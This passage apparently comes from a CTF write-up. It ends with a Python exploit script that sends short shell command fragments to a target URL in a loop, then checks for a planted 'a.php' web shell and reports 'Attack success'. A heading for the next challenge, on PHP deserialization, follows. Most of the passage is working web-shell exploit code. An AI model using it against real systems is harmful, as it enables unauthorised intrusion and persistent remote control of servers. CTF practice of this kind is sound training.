'>ec\\',

'sh z',
'sh a'
]

def writeFile(payload):
    data={
    "cmd":payload
    }
    requests.post(url,data=data)

def run():
    for p in payload:
        writeFile(p.strip())
        print("[*] create "+p.strip())
        time.sleep(1)

def check():
    response = requests.get(url+"a.php")
    if response.status_code == requests.codes.ok:
        print("[*] Attack success!!!Webshell is "+url+"a.php")

def main():
    run()
    check()

if __name__ == '__main__':
    main()
```

### web828(php反序列化)
